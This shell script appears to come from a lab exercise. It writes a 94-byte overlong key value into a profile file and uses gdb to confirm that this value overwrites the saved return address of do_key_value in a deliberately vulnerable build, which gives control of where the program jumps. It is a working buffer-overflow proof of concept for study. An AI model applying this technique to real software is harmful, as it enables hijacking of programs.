#!/bin/sh
# W406 O2 replay: a 94-byte literal returns do_key_value to a chosen address.
# Requires build-o2.sh first. No network, no card, loopback lab only.
set -eu
cd "$(dirname "$0")/.."
mkdir -p evidence
count=0

python3 - <<'PY'
n = 94
value = "=" + "".join(chr(ord("A") + (i % 26)) for i in range(n))
open("evidence/o2-L94.profile", "w", encoding="ascii").write(
    'cardinfo {\n    key CHV1 {\n        value = "' + value + '";\n    }\n}\n')
PY

text () { grep -q "$2" "evidence/o2-redirect.out" || { echo "FAIL missing $2"; exit 1; }; }

gdb -q -batch \
  -ex 'set pagination off' \
  -ex 'break do_key_value' \
  -ex 'run evidence/o2-L94.profile' \
  -ex 'break profile.c:999' \
  -ex 'continue' \
  -ex 'printf "SAVED_RIP_AT_SINK=%p\n", *(void**)($rbp+8)' \
  -ex 'printf "KEYLEN_REG=%lu\n", $r13' \
  -ex 'continue' \
  -ex 'printf "FAULT_PC=%p\n", $pc' \
  --args work/profile-vuln-o2 evidence/o2-L94.profile \
  > evidence/o2-redirect.out 2>&1
count=$((count + 1))
# Literal bytes 89..94 are KLMNOP; the two high bytes of the saved address
# stay 0x0000 because the literal is 94 bytes, so the target is canonical.
text gdb 'SAVED_RIP_AT_SINK=0x504f4e4d4c4b'
text gdb 'KEYLEN_REG=94'
text gdb 'FAULT_PC=0x504f4e4d4c4b'

printf 'O2_REDIRECT_OK %d/0\n' "$count"
